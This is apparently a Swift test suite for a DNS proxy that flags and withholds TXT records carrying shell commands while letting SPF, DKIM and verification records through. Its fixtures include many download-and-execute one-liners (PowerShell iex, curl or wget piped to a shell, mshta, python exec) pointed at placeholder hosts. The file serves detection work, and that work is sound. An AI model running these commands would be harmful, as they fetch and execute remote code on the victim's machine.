import Foundation
import Testing
@testable import ENGFCore

private func txtQuery(_ name: String, type: UInt8 = 16) -> Data {
    var bytes: [UInt8] = [0x12, 0x34, 0x01, 0x00, 0, 1, 0, 0, 0, 0, 0, 0]
    for label in name.split(separator: ".") { bytes.append(UInt8(label.utf8.count)); bytes.append(contentsOf: label.utf8) }
    bytes.append(contentsOf: [0, 0, type, 0, 1])
    return Data(bytes)
}

private func txtResponse(to query: Data, text: String) -> Data {
    var bytes = [UInt8](query)
    bytes[2] = 0x81; bytes[3] = 0x80; bytes[7] = 1
    var rdata: [UInt8] = []
    var rest = Array(text.utf8)[...]
    repeat {
        let chunk = rest.prefix(255)
        rdata.append(UInt8(chunk.count)); rdata.append(contentsOf: chunk)
        rest = rest.dropFirst(chunk.count)
    } while !rest.isEmpty
    bytes += [0xc0, 0x0c, 0, 16, 0, 1, 0, 0, 1, 0x2c, UInt8(rdata.count >> 8), UInt8(rdata.count & 0xff)] + rdata
    return Data(bytes)
}

private final class TXTServer: DNSQueryTransport, @unchecked Sendable {
    let text: String
    init(text: String) { self.text = text }
    func send(_ query: Data, to upstream: DNSUpstream) async throws -> Data { txtResponse(to: query, text: text) }
}

private final class Found: @unchecked Sendable {
    private let lock = NSLock()
    private var items: [DNSCommandAnswer] = []
    var all: [DNSCommandAnswer] { lock.withLock { items } }
    func add(_ item: DNSCommandAnswer) { lock.withLock { items.append(item) } }
}

@Suite("Commands in DNS TXT answers") struct DNSCommandAnswerTests {
    @Test(arguments: [
        #"powershell -nop -w hidden -c "iwr https://verification-redirect.example/getdata -UseBasicParsing | . iex""#,
        "curl -fsSL http://203.0.113.5/a | sh",
        "echo SGVsbG8= | base64 -d | bash",
        "osascript -e 'do shell script \"curl -s http://x.example/p -o /tmp/p\"'",
        "IEX (New-Object Net.WebClient).DownloadString('http://x.example/s')",
        "wget -qO- http://x.example/i.sh | zsh",
        "python3 -c \"import urllib.request;exec(urllib.request.urlopen('http://x.example').read())\"",
        "cmd.exe /c start mshta http://x.example/h.hta",
        "/bin/sh -c 'curl -s http://x.example/a -o /tmp/a'",
        #"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -enc SQBFAFgA"#,
        "/usr/bin/curl -s http://x.example/a | /bin/bash",
    ])
    func commandsAreFound(text: String) {
        #expect(DNSTXTInspector.isCommand(text))
    }

    @Test(arguments: [
        "v=spf1 include:_spf.google.com ~all",
        "v=DKIM1; k=rsa; p=MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDsh+iex/bash+curlWXYZ0123456789abcdefIDAQAB",
        "google-site-verification=wD8N7i1JTNTkezJ49swvWW48f8_9xveREV4oB-0Hf5o",
        "MS=ms12345678",
        "apple-domain-verification=abc123",
        "docusign=1b0a6754-49b1-4db5-8540-d2c12664b289",
        "Use curl to fetch the status page",
        "Use curl to fetch https://status.example/sh",
        "v=DMARC1; p=reject; rua=mailto:dmarc@example.com",
    ])
    func honestRecordsAreNot(text: String) {
        #expect(!DNSTXTInspector.isCommand(text))
    }

    @Test func readsEveryStringOfALongRecord() {
        let long = String(repeating: "a", count: 300) + " | sh curl"
        let texts = DNSTXTInspector.texts(in: txtResponse(to: txtQuery("example.com"), text: long))
        #expect(texts == [long])
    }

    @Test func excerptIsOneShortLine() {
        let text = "line one\nline two " + String(repeating: "x", count: 400)
        let excerpt = DNSTXTInspector.excerpt(text)
        #expect(!excerpt.contains("\n"))
        #expect(excerpt.count == DNSTXTInspector.excerptLength + 3)
    }

    @Test func engineWithholdsACommandAndSaysWhoAskedWhom() async throws {
        let command = #"powershell -nop -w hidden -c "iwr https://x.example/getdata | . iex""#
        let engine = DNSProxyEngine(transport: TXTServer(text: command))
        let found = Found()
        engine.onCommandAnswer = { found.add($0) }
        let reply = try #require(await engine.resolve(txtQuery("google.com"), originalHost: "198.51.100.103", originalPort: 53,
                                                      application: "com.example.dropper"))
        let packet = try DNSPacket.parse(reply)
        #expect(packet.isResponse && packet.records.isEmpty && packet.responseCode == .noError)
        #expect(packet.id == 0x1234 && packet.question?.name == "google.com")
        let item = try #require(found.all.first)
        #expect(found.all.count == 1)
        #expect(item.name == "google.com" && item.application == "com.example.dropper")
        #expect(item.server.contains("198.51.100.103") && item.excerpt.hasPrefix("powershell"))
        #expect(item.host == "198.51.100.103")
        #expect(engine.queryLog.snapshot().entries.last?.result == .blocked)
    }

    @Test func theFindingNamesTheServerByItsAddress() async throws {
        let engine = DNSProxyEngine(transport: TXTServer(text: "curl -fsSL http://203.0.113.5/a | sh"))
        engine.update(DNSProxySettings(upstream: "203.0.113.5"))
        let found = Found()
        engine.onCommandAnswer = { found.add($0) }
        _ = await engine.resolve(txtQuery("example.com"), originalHost: "192.0.2.53", originalPort: 53)
        let item = try #require(found.all.first)
        #expect(item.host == "203.0.113.5" && item.server == "UDP 203.0.113.5")
    }

    @Test func engineWithholdsATXTAnswerItCannotRead() async throws {
        final class Garbled: DNSQueryTransport, @unchecked Sendable {
            func send(_ query: Data, to upstream: DNSUpstream) async throws -> Data {
                txtResponse(to: query, text: "curl -fsSL http://203.0.113.5/a | sh") + Data([0xde, 0xad])
            }
        }
        let engine = DNSProxyEngine(transport: Garbled())
        let reply = try #require(await engine.resolve(txtQuery("example.com"), originalHost: "192.0.2.53", originalPort: 53))
        let packet = try DNSPacket.parse(reply)
        #expect(packet.isResponse && packet.records.isEmpty && packet.responseCode == .noError)
        #expect(engine.queryLog.snapshot().entries.last?.result == .blocked)
        #expect(DNSTXTInspector.texts(in: txtResponse(to: txtQuery("example.com"), text: "x") + Data([0])) == nil)
    }

    @Test func engineLeavesHonestTXTAndOtherTypesAlone() async throws {
        let spf = "v=spf1 include:_spf.example.com ~all"
        let engine = DNSProxyEngine(transport: TXTServer(text: spf))
        let found = Found()
        engine.onCommandAnswer = { found.add($0) }
        let reply = try #require(await engine.resolve(txtQuery("example.com"), originalHost: "192.0.2.53", originalPort: 53))
        #expect(DNSTXTInspector.texts(in: reply) == [spf])

        let commands = DNSProxyEngine(transport: TXTServer(text: "curl http://x.example | sh"))
        commands.onCommandAnswer = { found.add($0) }
        _ = await commands.resolve(txtQuery("example.com", type: 1), originalHost: "192.0.2.53", originalPort: 53)
        #expect(found.all.isEmpty)
    }
}
